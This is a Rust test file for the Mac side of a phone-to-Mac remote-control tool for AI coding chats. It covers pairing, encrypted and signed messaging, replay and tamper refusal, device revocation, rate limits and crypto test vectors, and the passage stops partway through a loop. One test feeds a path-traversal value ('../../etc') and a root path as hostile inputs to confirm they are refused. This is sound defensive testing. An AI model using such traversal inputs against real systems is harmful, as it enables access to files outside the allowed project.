//! The Mac's half of the threat model and the rules, against a fake relay and a fake app; and the shared vectors.

use crate::live;
use crate::mac::{ChatView, Engine, Host, RelayApi, Saved};
use crate::proto::{self, Claim, Dir, Envelope, Identity};
use crate::rules::{self, Answer, Cli, Delivery, Need, Project, SessionInfo, Start, project_id};
use serde_json::{Value, json};
use std::sync::Mutex;

// ---------------------------------------------------------------- fakes

#[derive(Default)]
struct FakeRelay {
    calls: Mutex<Vec<(String, Value)>>,
    /// Functions that answer `{ok: false}`.
    refuse: Mutex<Vec<&'static str>>,
    /// What `push` answers ("queued" when unset).
    push: Mutex<Option<&'static str>>,
}

impl RelayApi for FakeRelay {
    fn mutation(&self, name: &str, args: Value) -> anyhow::Result<Value> {
        self.calls.lock().unwrap().push((name.to_string(), args));
        if self.refuse.lock().unwrap().contains(&name) {
            return Ok(json!({"ok": false, "code": "unreachable"}));
        }
        if name == "push" {
            return Ok(json!({"ok": true, "push": self.push.lock().unwrap().unwrap_or("queued")}));
        }
        Ok(json!({"ok": true}))
    }
}

impl FakeRelay {
    fn sent(&self) -> Vec<Value> {
        self.calls.lock().unwrap().iter().filter(|(n, _)| n == "send").map(|(_, a)| a.clone()).collect()
    }
}

#[derive(Default)]
struct FakeHost {
    calls: Mutex<Vec<String>>,
    answers: Mutex<Vec<Answer>>,
    starts: Mutex<Vec<(String, Cli, String)>>,
    needs: Mutex<Vec<Need>>,
    /// Minor 1: the starts' models and how many images each send or start carried.
    models: Mutex<Vec<Option<String>>>,
    atts: Mutex<Vec<Value>>,
    /// The fake chat's events: (seq, item). `chat_view` returns those after the cursor.
    events: Mutex<Vec<(u64, Value)>>,
    live: Mutex<Value>,
    frames: Mutex<Vec<Vec<u8>>>,
    stored: Mutex<Vec<(usize, &'static str)>>,
    /// Minor 2.
    meta: Mutex<Value>,
    notes: Mutex<Vec<String>>,
    model: Mutex<Vec<String>>,
    heard: Mutex<Vec<(usize, &'static str)>>,
    outq: Mutex<Vec<(String, String, Value)>>,
    /// Minor 3: the first chat's state, and whether the person is at the Mac.
    state: Mutex<Option<&'static str>>,
    at_mac: Mutex<bool>,
    /// The app is still loading.
    loading: Mutex<bool>,
    /// What `chat_view` was asked about pictures.
    pictures: Mutex<Vec<bool>>,
    /// The pictures asked for, by key.
    images: Mutex<Vec<String>>,
    /// The time, for a test that needs one that moves: each `send` takes 61 seconds of it.
    clock: std::sync::atomic::AtomicU64,
}

const PROJECT: &str = "/private/tmp/coool-remote-test/app";

impl Host for FakeHost {
    fn sessions(&self) -> Vec<SessionInfo> {
        vec![
            SessionInfo::new("claude:chat1", "Invented chat", "app", Cli::Claude, self.state.lock().unwrap().unwrap_or("idle"), "haiku", 5, true),
            SessionInfo::new("claude:term", "A terminal session", "app", Cli::Claude, "idle", "", 4, false),
        ]
    }
    fn needs(&self) -> Vec<Need> {
        self.needs.lock().unwrap().clone()
    }
    fn projects(&self) -> Vec<Project> {
        vec![Project { id: project_id(PROJECT), name: "app".into(), path: PROJECT.into() }]
    }
    fn default_mode(&self, _: Cli) -> Option<String> {
        // The person's default is Bypass: a remote start must not use it.
        Some("bypassPermissions".into())
    }
    fn chat_tail(&self, _: &str, _: usize) -> Result<Value, String> {
        Ok(json!([]))
    }
    fn answer(&self, need: &Need, a: &Answer, by: &str) -> Result<(), String> {
        self.calls.lock().unwrap().push(format!("answer {} by {by}", need.id));
        self.answers.lock().unwrap().push(a.clone());
        Ok(())
    }
    fn send(&self, s: &str, text: &str, how: Delivery, atts: &[Value], by: &str) -> Result<Option<String>, String> {
        self.calls.lock().unwrap().push(format!("send {s} {text} by {by}{}", if how == Delivery::Send { String::new() } else { format!(" ({how:?})") }));
        self.atts.lock().unwrap().extend(atts.iter().cloned());
        self.clock.fetch_add(61_000, std::sync::atomic::Ordering::SeqCst);
        Ok((how != Delivery::Send).then(|| "note-1".to_string()))
    }
    fn stop(&self, s: &str, by: &str) -> Result<(), String> {
        self.calls.lock().unwrap().push(format!("stop {s} by {by}"));
        Ok(())
    }
    fn start(&self, s: &Start, atts: &[Value], by: &str) -> Result<String, String> {
        self.calls.lock().unwrap().push(format!("start by {by}"));
        self.starts.lock().unwrap().push((s.project.path.clone(), s.cli, s.mode.to_string()));
        self.models.lock().unwrap().push(s.model.clone());
        self.atts.lock().unwrap().extend(atts.iter().cloned());
        Ok("claude:new".into())
    }
    fn changed(&self) {}
    fn ready(&self) -> bool {
        !*self.loading.lock().unwrap()
    }
    fn at_mac(&self) -> bool {
        *self.at_mac.lock().unwrap()
    }
    fn models(&self, cli: Cli) -> Vec<String> {
        match cli {
            Cli::Claude => vec!["haiku".into(), "sonnet".into()],
            Cli::Codex => vec!["gpt-5-codex".into()],
        }
    }
    fn options(&self) -> Value {
        json!({"claude": {"models": [{"id": "haiku", "label": "Haiku"}], "modes": ["default", "acceptEdits", "plan"]}})
    }
    fn overview(&self) -> Value {
        json!({"projects": [{"name": "app", "working": 1}], "usage": {"claude": {"windows": [{"label": "Session", "percent": 40}]}}})
    }
    fn chat_view(&self, session: &str, since: Option<u64>, pictures: bool) -> Result<ChatView, String> {
        self.pictures.lock().unwrap().push(pictures);
        if session != "claude:chat1" {
            return Err("only chats coool runs".into());
        }
        let ev = self.events.lock().unwrap();
        let items = ev.iter().filter(|(q, _)| since.is_none_or(|c| *q > c)).map(|(_, v)| v.clone()).collect();
        Ok(ChatView { items, cursor: ev.last().map(|(q, _)| *q).unwrap_or(0), live: self.live.lock().unwrap().clone(), meta: self.meta.lock().unwrap().clone() })
    }
    fn chat_image(&self, session: &str, key: &str) -> Result<Vec<u8>, String> {
        self.images.lock().unwrap().push(key.into());
        if session == "claude:chat1" && key == "k1" { Ok(vec![0xff, 0xd8, 0xff, 1, 2, 3]) } else { Err("no such image".into()) }
    }
    fn device_frame(&self, _session: &str, device: &str) -> Result<Option<Vec<u8>>, String> {
        if device != "browser" {
            return Err("that panel isn't open".into());
        }
        Ok(self.frames.lock().unwrap().pop())
    }
    fn store_image(&self, img: &live::Image) -> Result<Value, String> {
        assert_ne!(img.kind, live::Kind::Audio, "a recording is never stored as an attachment");
        self.stored.lock().unwrap().push((img.bytes.len(), img.mime));
        Ok(json!({"name": format!("iPhone file.{}", img.ext.clone().unwrap_or("png".into())), "mime": img.mime, "size": img.bytes.len(), "kind": if img.kind == live::Kind::File { "file" } else { "image" }, "key": "abc"}))
    }
    fn note(&self, session: &str, n: &rules::NoteAction, by: &str) -> Result<(), String> {
        if n.note != "note-1" {
            return Err("no such queued note in that chat".into());
        }
        self.notes.lock().unwrap().push(format!("{} {session} {} by {by}", if n.now { "now" } else { "cancel" }, n.note));
        Ok(())
    }
    fn chat_models(&self, session: &str) -> Vec<String> {
        if session == "claude:chat1" { vec!["haiku".into(), "sonnet".into()] } else { vec![] }
    }
    fn set_model(&self, session: &str, model: &str, by: &str) -> Result<(), String> {
        self.model.lock().unwrap().push(format!("{session} {model} by {by}"));
        Ok(())
    }
    fn transcribe(&self, job: crate::Transcribe) -> Result<(), String> {
        self.heard.lock().unwrap().push((job.audio.len(), job.mime));
        self.outq.lock().unwrap().push((job.device.clone(), "result".into(), json!({"of": job.of, "t": "transcribe", "ok": true, "text": "add a retry", "heard": "words"})));
        Ok(())
    }
    fn outbox(&self) -> Vec<(String, String, Value)> {
        std::mem::take(&mut *self.outq.lock().unwrap())
    }
}

impl FakeHost {
    fn calls(&self) -> Vec<String> {
        self.calls.lock().unwrap().clone()
    }
}

/// A phone: its keys and counter, sealing messages for the Mac and opening the Mac's.
struct TestPhone {
    id: Identity,
    device_id: String,
    counter: u64,
}

impl TestPhone {
    fn new() -> Self {
        TestPhone { id: Identity::generate(), device_id: proto::random_id(), counter: 0 }
    }
    fn keys(&self, mac: &Engine, mac_box_pub: &str) -> proto::SessionKeys {
        let shared = self.id.shared(mac_box_pub).unwrap();
        proto::session_keys(shared.as_ref(), mac.mac_id(), &self.device_id, mac_box_pub, &self.id.box_pub())
    }
    /// (counter, ciphertext) of a message sent `age_ms` ago.
    fn seal(&mut self, mac: &Engine, mac_box_pub: &str, t: &str, b: Value, now: u64, age_ms: u64) -> (u64, String) {
        self.counter = proto::next_counter(self.counter, now);
        let env = serde_json::to_vec(&Envelope::new(t, b, now - age_ms)).unwrap();
        let ct = proto::seal(self.keys(mac, mac_box_pub).d2m.as_ref(), Dir::D2m, mac.mac_id(), &self.device_id, self.counter, &env).unwrap();
        (self.counter, ct)
    }
    /// The Mac's messages to this phone among the relay calls, decrypted.
    fn received(&self, mac: &Engine, mac_box_pub: &str, relay: &FakeRelay) -> Vec<Envelope> {
        let k = self.keys(mac, mac_box_pub);
        relay
            .sent()
            .into_iter()
            .filter(|a| a["deviceId"] == self.device_id.as_str())
            .map(|a| {
                let pt = proto::open(k.m2d.as_ref(), Dir::M2d, mac.mac_id(), &self.device_id, a["counter"].as_u64().unwrap(), a["ciphertext"].as_str().unwrap()).unwrap();
                serde_json::from_slice(&pt).unwrap()
            })
            .collect()
    }
}

const NOW: u64 = 1_763_640_000_000;

/// A Mac with one phone paired through the real pairing steps (claim checked, then the click).
fn paired() -> (Engine, String, FakeRelay, FakeHost, TestPhone) {
    let mac_id = Identity::generate();
    let mac_box_pub = mac_id.box_pub();
    let mut mac = Engine::new(Saved { enabled: true, relay: "https://example.convex.cloud".into(), ..Default::default() }, mac_id, None);
    let relay = FakeRelay::default();
    let host = FakeHost::default();
    let view = mac.pair_start(&relay, NOW).unwrap();
    let mut phone = TestPhone::new();
    let claim = claim_for(&view.url, &phone, "Ada's iPhone", None);
    mac.handle_inbox(&relay, &host, &json!({"ok": true, "claims": [claim], "messages": [], "devices": []}), &|| NOW);
    let code = mac.status(NOW).pairing.unwrap().claim.unwrap().code;
    assert_eq!(code.len(), 6);
    assert!(mac.saved.devices.is_empty(), "not paired before the click");
    mac.pair_confirm(&relay, NOW).unwrap();
    assert_eq!(mac.saved.devices.len(), 1);
    phone.counter = 0;
    (mac, mac_box_pub, relay, host, phone)
}

fn query(url: &str, k: &str) -> String {
    url.split(['?', '&']).find_map(|p| p.strip_prefix(&format!("{k}="))).unwrap().to_string()
}

/// The phone's claim of the pairing in `url` (as remote/phone/src/phone.mjs makes it). `secret`: a wrong one.
fn claim_for(url: &str, phone: &TestPhone, name: &str, secret: Option<[u8; 32]>) -> Value {
    let s = secret.map(|s| s.to_vec()).unwrap_or_else(|| proto::unb64u(&query(url, "s"), Some(32)).unwrap());
    let k = proto::pairing_keys(&s);
    let pairing_id = query(url, "p");
    let name_box = proto::seal_name(k.name.as_ref(), &pairing_id, &phone.device_id, name, [1; 12]);
    let mut c = Claim { pairing_id, device_id: phone.device_id.clone(), sign_pub: phone.id.sign_pub(), box_pub: phone.id.box_pub(), name_box, proof_mac: String::new() };
    c.proof_mac = proto::proof(k.mac.as_ref(), &c);
    serde_json::to_value(&c).unwrap()
}

fn deliver(mac: &mut Engine, relay: &FakeRelay, host: &FakeHost, phone: &TestPhone, counter: u64, ct: &str, now: u64) {
    let inbox = json!({"ok": true, "claims": [], "devices": [], "messages": [{"deviceId": phone.device_id, "counter": counter, "ciphertext": ct, "createdAt": now}]});
    mac.handle_inbox(relay, host, &inbox, &|| now);
}

fn results(phone: &TestPhone, mac: &Engine, mbp: &str, relay: &FakeRelay) -> Vec<Value> {
    phone.received(mac, mbp, relay).into_iter().filter(|e| e.t == "result").map(|e| e.b).collect()
}

// ---------------------------------------------------------------- pairing

#[test]
fn pairing_does_not_complete_without_the_click() {
    let id = Identity::generate();
    let mut mac = Engine::new(Saved { relay: "https://example.convex.cloud".into(), ..Default::default() }, id, None);
    let (relay, host) = (FakeRelay::default(), FakeHost::default());
    assert!(mac.pair_confirm(&relay, NOW).is_err(), "nothing to confirm");
    let view = mac.pair_start(&relay, NOW).unwrap();
    assert!(mac.pair_confirm(&relay, NOW).is_err(), "no claim yet");
    let phone = TestPhone::new();
    mac.handle_inbox(&relay, &host, &json!({"ok": true, "claims": [claim_for(&view.url, &phone, "Phone", None)], "messages": []}), &|| NOW);
    assert!(mac.status(NOW).pairing.unwrap().claim.is_some());
    assert!(mac.saved.devices.is_empty());
    assert!(!relay.calls.lock().unwrap().iter().any(|(n, _)| n == "confirmPairing"));
    // Cancel instead of Pair: no device, and the relay is told.
    mac.pair_cancel(&relay, NOW);
    assert!(mac.saved.devices.is_empty());
    assert!(relay.calls.lock().unwrap().iter().any(|(n, _)| n == "cancelPairing"));
    assert!(mac.pair_confirm(&relay, NOW).is_err());
}

#[test]
fn a_claim_without_the_secret_is_ignored() {
    let id = Identity::generate();
    let mut mac = Engine::new(Saved { relay: "https://example.convex.cloud".into(), ..Default::default() }, id, None);
    let (relay, host) = (FakeRelay::default(), FakeHost::default());
    let view = mac.pair_start(&relay, NOW).unwrap();
    let phone = TestPhone::new();
    mac.handle_inbox(&relay, &host, &json!({"ok": true, "claims": [claim_for(&view.url, &phone, "Guess", Some([7; 32]))], "messages": []}), &|| NOW);
    assert!(mac.status(NOW).pairing.unwrap().claim.is_none());
    assert!(mac.pair_confirm(&relay, NOW).is_err());
}

#[test]
fn the_pairing_code_expires_after_two_minutes() {
    let id = Identity::generate();
    let mut mac = Engine::new(Saved { relay: "https://example.convex.cloud".into(), ..Default::default() }, id, None);
    let relay = FakeRelay::default();
    let v = mac.pair_start(&relay, NOW).unwrap();
    assert_eq!(v.expires_at, NOW + 120_000);
    assert!(mac.status(NOW + 121_000).pairing.is_none());
}

// ---------------------------------------------------------------- messages

#[test]
fn a_message_is_acted_on_once_and_a_replay_is_refused() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    let (c, ct) = phone.seal(&mac, &mbp, "send", json!({"session": "claude:chat1", "text": "hello"}), NOW, 0);
    deliver(&mut mac, &relay, &host, &phone, c, &ct, NOW);
    deliver(&mut mac, &relay, &host, &phone, c, &ct, NOW + 10);
    assert_eq!(host.calls(), vec!["send claude:chat1 hello by Ada's iPhone"]);
    // An older message (lower counter) after a newer one: refused too.
    let (c2, ct2) = phone.seal(&mac, &mbp, "stop", json!({"session": "claude:chat1"}), NOW, 0);
    let (c3, ct3) = phone.seal(&mac, &mbp, "send", json!({"session": "claude:chat1", "text": "later"}), NOW, 0);
    deliver(&mut mac, &relay, &host, &phone, c3, &ct3, NOW);
    deliver(&mut mac, &relay, &host, &phone, c2, &ct2, NOW);
    assert_eq!(host.calls().len(), 2);
    // And acknowledged, so the relay deletes them.
    assert!(relay.calls.lock().unwrap().iter().any(|(n, a)| n == "ack" && a["dir"] == "d2m" && a["upTo"].as_u64() == Some(c)));
}

#[test]
fn a_tampered_or_misrouted_message_is_refused() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    let (c, ct) = phone.seal(&mac, &mbp, "send", json!({"session": "claude:chat1", "text": "x"}), NOW, 0);
    let mut b = proto::unb64u(&ct, None).unwrap();
    b[0] ^= 1;
    deliver(&mut mac, &relay, &host, &phone, c, &proto::b64u(&b), NOW);
    // Sealed for another counter than the one it arrives under.
    deliver(&mut mac, &relay, &host, &phone, c + 1, &ct, NOW);
    assert!(host.calls().is_empty());
    assert!(mac.actions.iter().all(|a| a.kind == "refused"));
    // The untouched one still works (the bad ones didn't move the high-water mark).
    deliver(&mut mac, &relay, &host, &phone, c, &ct, NOW);
    assert_eq!(host.calls().len(), 1);
}

#[test]
fn a_removed_device_is_refused_on_the_mac_even_if_the_relay_still_delivers() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    // The relay can't be reached: the Mac removes the device anyway and keeps the revocation to retry.
    relay.refuse.lock().unwrap().push("revokeDevice");
    let (c, ct) = phone.seal(&mac, &mbp, "send", json!({"session": "claude:chat1", "text": "x"}), NOW, 0);
    mac.remove_device(Some(&relay), &phone.device_id.clone(), NOW).unwrap();
    assert_eq!(mac.saved.pending_revokes, vec![phone.device_id.clone()]);
    deliver(&mut mac, &relay, &host, &phone, c, &ct, NOW);
    assert!(host.calls().is_empty());
    assert_eq!(mac.actions.last().unwrap().kind, "refused");
    // Nothing goes to it either.
    host.needs.lock().unwrap().push(perm_need());
    let before = relay.sent().len();
    mac.tick(&relay, &host, NOW);
    assert_eq!(relay.sent().len(), before);
    // Retried once the relay answers.
    relay.refuse.lock().unwrap().clear();
    mac.flush_revokes(&relay, NOW);
    assert!(mac.saved.pending_revokes.is_empty());
}

#[test]
fn a_command_older_than_sixty_seconds_is_dropped_and_reported_expired() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    let (c, ct) = phone.seal(&mac, &mbp, "send", json!({"session": "claude:chat1", "text": "old"}), NOW, 61_000);
    deliver(&mut mac, &relay, &host, &phone, c, &ct, NOW);
    assert!(host.calls().is_empty());
    let r = results(&phone, &mac, &mbp, &relay);
    assert_eq!(r.last().unwrap()["error"], "expired");
    // Fresh by the phone's clock but queued at the relay over a minute ago (the Mac was asleep): dropped too.
    let (c, ct) = phone.seal(&mac, &mbp, "stop", json!({"session": "claude:chat1"}), NOW, 0);
    let inbox = json!({"ok": true, "messages": [{"deviceId": phone.device_id, "counter": c, "ciphertext": ct, "createdAt": NOW - 61_000}]});
    mac.handle_inbox(&relay, &host, &inbox, &|| NOW);
    assert!(host.calls().is_empty());
}

fn perm_need() -> Need {
    Need { command: Some("echo hi".into()), ..Need::new("1:req-1", "claude:chat1", "permission", "Bash", "Run echo") }
}

#[test]
fn an_answer_can_only_allow_once_or_deny() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    host.needs.lock().unwrap().push(perm_need());
    for b in [json!({"need": "1:req-1", "choice": "always"}), json!({"need": "1:req-1", "choice": "remember", "remember": "chat-edits"}), json!({"need": "1:req-1", "choice": "option", "option": "Always allow"})] {
        let (c, ct) = phone.seal(&mac, &mbp, "answer", b, NOW, 0);
        deliver(&mut mac, &relay, &host, &phone, c, &ct, NOW);
    }
    assert!(host.answers.lock().unwrap().is_empty());
    assert!(results(&phone, &mac, &mbp, &relay).iter().all(|r| r["ok"] == false));
    let (c, ct) = phone.seal(&mac, &mbp, "answer", json!({"need": "1:req-1", "choice": "allow_once", "remember": "project-rule", "always": true}), NOW, 0);
    deliver(&mut mac, &relay, &host, &phone, c, &ct, NOW);
    assert_eq!(*host.answers.lock().unwrap(), vec![Answer::AllowOnce]);
    assert_eq!(mac.actions.last().unwrap().detail, "allowed Bash");
    assert_eq!(mac.actions.last().unwrap().device, "Ada's iPhone");
}

#[test]
fn start_refuses_unknown_projects_and_paths_and_never_bypasses() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    for b in [
        json!({"project": project_id("/somewhere/else"), "cli": "claude", "text": "hi"}),
        json!({"project": PROJECT, "cli": "claude", "text": "hi"}),
        json!({"project": project_id(PROJECT), "path": "/", "cli": "claude", "text": "hi"}),
        json!({"project": "../../etc", "cli": "claude", "text": "hi"}),
    ] {
        let (c, ct) = phone.seal(&mac, &mbp, "start", b, NOW, 0);
        deliver(&mut mac, &relay, &host, &phone, c, &ct, NOW);
    }
    assert!(host.starts.lock().unwrap().is_empty());
    // A minute on (the refused starts count against the limit of five a minute).
    let later = NOW + 61_000;
    let (c, ct) = phone.seal(&mac, &mbp, "start", json!({"project": project_id(PROJECT), "cli": "claude", "text": "hi"}), later, 0);
    deliver(&mut mac, &relay, &host, &phone, c, &ct, later);
    // Minor 1: a mode the phone names must be an asking one; Bypass and full access are refused, not swapped.
    for (cli, mode) in [("codex", "danger-full-access"), ("codex", "never"), ("claude", "bypassPermissions"), ("claude", "dontAsk"), ("claude", "")] {
        let (c, ct) = phone.seal(&mac, &mbp, "start", json!({"project": project_id(PROJECT), "cli": cli, "text": "hi", "mode": mode}), later, 0);
        deliver(&mut mac, &relay, &host, &phone, c, &ct, later);
    }
    assert_eq!(*host.starts.lock().unwrap(), vec![(PROJECT.to_string(), Cli::Claude, "default".to_string())]);
    let refused = results(&phone, &mac, &mbp, &relay);
    assert_eq!(refused.iter().filter(|r| r["error"] == "a chat started from the phone can't use that mode").count(), 4, "{refused:?}");
}

#[test]
fn send_and_stop_reach_only_chats_coool_runs() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    for (t, b) in [("send", json!({"session": "claude:term", "text": "x"})), ("stop", json!({"session": "claude:term"})), ("send", json!({"session": "nope", "text": "x"}))] {
        let (c, ct) = phone.seal(&mac, &mbp, t, b, NOW, 0);
        deliver(&mut mac, &relay, &host, &phone, c, &ct, NOW);
    }
    assert!(host.calls().is_empty());
}

#[test]
fn commands_are_rate_limited_per_device() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    for i in 0..25 {
        let (c, ct) = phone.seal(&mac, &mbp, "send", json!({"session": "claude:chat1", "text": format!("m{i}")}), NOW, 0);
        deliver(&mut mac, &relay, &host, &phone, c, &ct, NOW + i);
    }
    assert_eq!(host.calls().len(), 20);
}

#[test]
fn hello_gets_a_snapshot_and_changes_follow() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    let (c, ct) = phone.seal(&mac, &mbp, "hello", json!({}), NOW, 0);
    deliver(&mut mac, &relay, &host, &phone, c, &ct, NOW);
    let got = phone.received(&mac, &mbp, &relay);
    let snap = got.iter().find(|e| e.t == "snapshot").unwrap();
    assert_eq!(snap.b["sessions"].as_array().unwrap().len(), 2);
    let projects = got.iter().find(|e| e.t == "projects").unwrap();
    assert_eq!(projects.b["projects"][0]["id"], project_id(PROJECT).as_str());
    assert!(!serde_json::to_string(&projects.b).unwrap().contains("/private/tmp"), "no path goes to the phone");
    mac.tick(&relay, &host, NOW);
    host.needs.lock().unwrap().push(perm_need());
    mac.tick(&relay, &host, NOW + 1000);
    host.needs.lock().unwrap().clear();
    mac.tick(&relay, &host, NOW + 2000);
    let ts: Vec<String> = phone.received(&mac, &mbp, &relay).into_iter().map(|e| e.t).collect();
    assert!(ts.contains(&"need".to_string()) && ts.contains(&"need_gone".to_string()));
}

#[test]
fn every_relay_request_is_signed_by_the_mac() {
    let (mac, _mbp, relay, _host, _phone) = paired();
    let _ = mac;
    for (name, a) in relay.calls.lock().unwrap().iter() {
        assert!(a["sig"].as_str().is_some_and(|s| s.len() == 86), "{name} unsigned");
    }
}

// ---------------------------------------------------------------- vectors

#[test]
fn matches_the_shared_vectors() {
    let v: Value = serde_json::from_str(include_str!("../tests/vectors.json")).unwrap();
    let s = |k: &str| v[k].as_str().unwrap().to_string();
    let key = |p: &str| proto::key32(v.pointer(p).unwrap().as_str().unwrap()).unwrap();
    let mac = Identity::from_raw(&key("/mac/boxPriv"), &key("/mac/signPriv"));
    let dev = Identity::from_raw(&key("/dev/boxPriv"), &key("/dev/signPriv"));
    assert_eq!(mac.box_pub(), v["mac"]["boxPub"]);
    assert_eq!(mac.sign_pub(), v["mac"]["signPub"]);
    assert_eq!(dev.box_pub(), v["dev"]["boxPub"]);
    let k = proto::pairing_keys(&proto::unb64u(&s("secret"), Some(32)).unwrap());
    assert_eq!(proto::b64u(k.relay.as_ref()), s("relayKey"));
    let c = Claim { pairing_id: s("pairingId"), device_id: s("deviceId"), sign_pub: dev.sign_pub(), box_pub: dev.box_pub(), name_box: s("nameBox"), proof_mac: s("proofMac") };
    assert!(proto::proof_ok(k.mac.as_ref(), &c));
    assert_eq!(proto::proof(k.relay.as_ref(), &c), s("proofRelay"));
    assert_eq!(proto::open_name(k.name.as_ref(), &c.pairing_id, &c.device_id, &c.name_box).unwrap(), "Ada's iPhone");
    assert_eq!(proto::seal_name(k.name.as_ref(), &c.pairing_id, &c.device_id, "Ada's iPhone", [5; 12]), s("nameBox"));
    let code = proto::pairing_code(k.code.as_ref(), &proto::CodeInput { pairing_id: &c.pairing_id, mac_id: &s("macId"), mac_sign_pub: &mac.sign_pub(), mac_box_pub: &mac.box_pub(), device_id: &c.device_id, dev_sign_pub: &dev.sign_pub(), dev_box_pub: &dev.box_pub() });
    assert_eq!(code, s("code"));
    let shared = mac.shared(&dev.box_pub()).unwrap();
    assert_eq!(proto::b64u(shared.as_ref()), s("shared"));
    let sk = proto::session_keys(shared.as_ref(), &s("macId"), &s("deviceId"), &mac.box_pub(), &dev.box_pub());
    assert_eq!(proto::b64u(sk.m2d.as_ref()), s("m2d"));
    assert_eq!(proto::b64u(sk.d2m.as_ref()), s("d2m"));
    assert_eq!(proto::b64u(sk.push.as_ref()), s("pushKey"));
    assert_eq!(proto::push_ref(sk.push.as_ref(), "claude:abc"), s("pushRef"));
    // Minor 3: always allow. The same bytes, digests and code, and the kept signatures verify.
    let a = &v["always"];
    let t = |k: &str| a[k].as_str().unwrap();
    let need: Need = serde_json::from_value(a["need"].clone()).unwrap();
    let (at, nonce) = (a["at"].as_u64().unwrap(), a["need"]["always_nonce"].as_str().unwrap());
    assert_eq!((need.digest().as_str(), need.always[0].digest().as_str()), (t("needDigest"), t("ruleDigest")));
    let cut: Need = serde_json::from_value(a["cutNeed"].clone()).unwrap();
    assert_eq!(cut.digest(), t("cutNeedDigest"));
    let bytes = proto::always_bytes(&s("macId"), &s("deviceId"), &need.digest(), &need.always[0].digest(), nonce, at);
    assert_eq!(proto::sha256_hex(std::str::from_utf8(&bytes).unwrap()), t("bytesSha256"));
    assert!(proto::verify_p256(t("key"), t("sig"), &bytes));
    let enrol = proto::enrol_bytes(&s("macId"), &s("deviceId"), t("key"), t("open"), t("nonce"), a["at"].as_u64().unwrap());
    assert_eq!(proto::sha256_hex(std::str::from_utf8(&enrol).unwrap()), t("enrolBytesSha256"));
    assert!(proto::verify_p256(t("key"), t("enrolSig"), &enrol) && !proto::verify_p256(t("key"), t("sig"), &enrol));
    assert_eq!(proto::enrol_commit(&s("macId"), &s("deviceId"), t("key"), t("open")), t("commit"));
    assert_eq!(proto::enrol_code(&s("macId"), &s("deviceId"), t("key"), t("open"), t("nonce")), t("code"));
    let body = json!({"choice": "always", "rule": "1", "nonce": nonce, "at": at, "sig": t("sig")});
    assert_eq!(rules::check_always(&need, &body, &s("macId"), &s("deviceId"), Some(t("key")), Some(nonce), at), Ok(Answer::Always(need.always[0].clone())));
    let counter = v["counter"].as_u64().unwrap();
    assert_eq!(proto::seal(sk.d2m.as_ref(), Dir::D2m, &s("macId"), &s("deviceId"), counter, s("envelope").as_bytes()).unwrap(), s("sealedD2m"));
    let pt = proto::open(sk.d2m.as_ref(), Dir::D2m, &s("macId"), &s("deviceId"), counter, &s("sealedD2m")).unwrap();
    assert_eq!(String::from_utf8(pt).unwrap(), s("envelope"));
    let fields = [s("macId"), s("deviceId"), "m2d".into(), counter.to_string(), proto::sha256_hex("abc")];
    let fields: Vec<&str> = fields.iter().map(String::as_str).collect();
    assert_eq!(mac.sign(&proto::request_bytes("send", &fields, 1763640000000)), s("requestSig"));
    assert_eq!(proto::pair_url("https://example.convex.cloud", &s("macId"), &s("pairingId"), &s("secret"), &mac.sign_pub(), &mac.box_pub()), s("pairUrl"));
    // Minor 1: an image's upload parts, and the last one sealed.
    let mut bytes = b"\x89PNG\r\n\x1a\n".to_vec();
    bytes.extend(std::iter::repeat_n(7u8, live::CHUNK));
    let parts = live::chunks(&bytes, &json!({"upload": "0f0e0d0c0b0a09080706050403020100"}));
    let want = v["uploadParts"].as_array().unwrap();
    assert_eq!(parts.len(), want.len());
    for (p, w) in parts.iter().zip(want) {
        for k in ["upload", "part", "parts", "size"] {
            assert_eq!(p[k], w[k], "{k}");
        }
        assert_eq!(proto::sha256_hex(p["data"].as_str().unwrap()), w["dataSha256"].as_str().unwrap());
    }
    let env: Envelope = serde_json::from_str(&s("uploadEnvelope")).unwrap();
    assert_eq!(env.b, parts[1]);
    assert_eq!(proto::seal(sk.d2m.as_ref(), Dir::D2m, &s("macId"), &s("deviceId"), counter + 1, s("uploadEnvelope").as_bytes()).unwrap(), s("sealedUpload"));
    // The Mac takes those parts as one image.
    let mut u = live::Uploads::default();
    assert_eq!(u.take("d", &parts[0], 0), Ok(live::Step::More));
    assert!(matches!(u.take("d", &parts[1], 0), Ok(live::Step::Done(ref i)) if i.bytes == bytes && i.mime == "image/png"));
}

/// Whatever the phone shows of a request is in what it signs: nothing on the way can show the person something else.
#[test]
fn the_signature_covers_all_that_is_shown() {
    let v: Value = serde_json::from_str(include_str!("../tests/vectors.json")).unwrap();
    let (need, (mac, dev)) = (v["always"]["need"].clone(), (v["macId"].as_str().unwrap(), v["deviceId"].as_str().unwrap()));
    let a = &v["always"];
    let (at, nonce) = (a["at"].as_u64().unwrap(), need["always_nonce"].as_str().unwrap());
    let body = json!({"choice": "always", "rule": "1", "nonce": nonce, "at": at, "sig": a["sig"]});
    let check = |n: &Value| rules::check_always(&serde_json::from_value(n.clone()).unwrap(), &body, mac, dev, a["key"].as_str(), Some(nonce), at);
    assert!(check(&need).is_ok());
    // Every field of a need but the list of rules (the one chosen is signed by itself) and the nonce.
    let known: Need = serde_json::from_value(need.clone()).unwrap();
    let fields: Vec<String> = serde_json::to_value(&known).unwrap().as_object().unwrap().keys().filter(|k| *k != "always").cloned().collect();
    assert_eq!(fields.len(), 15, "a new field? it belongs in Need::digest: {fields:?}");
    for (path, x) in [
        ("/id", json!("3:req-1:58-9f3c2a1b7d5e4f60")),
        ("/session", json!("x")),
        ("/tool", json!("x")),
        ("/summary", json!("x")),
        ("/command", json!("x")),
        ("/explanation", json!("x")),
        ("/risk", json!("x")),
        ("/what", json!("x")),
        ("/plan", json!("x")),
        ("/questions/0/question", json!("x")),
        ("/questions/0/options/1", json!("x")),
        ("/questions/0/multi", json!(false)),
        ("/questions/0/allow_other", json!(true)),
        ("/diff/path", json!("x")),
        ("/diff/before", json!("x")),
        ("/diff/after", json!("x")),
        ("/read/what", json!("x")),
        ("/read/why", json!("x")),
        ("/read/check/0", json!("x")),
        ("/details/0/name", json!("x")),
        ("/details/1/value", json!("x")),
        ("/input", json!("5f".repeat(32))),
        ("/always/0/update", json!("x")),
    ] {
        let mut n = need.clone();
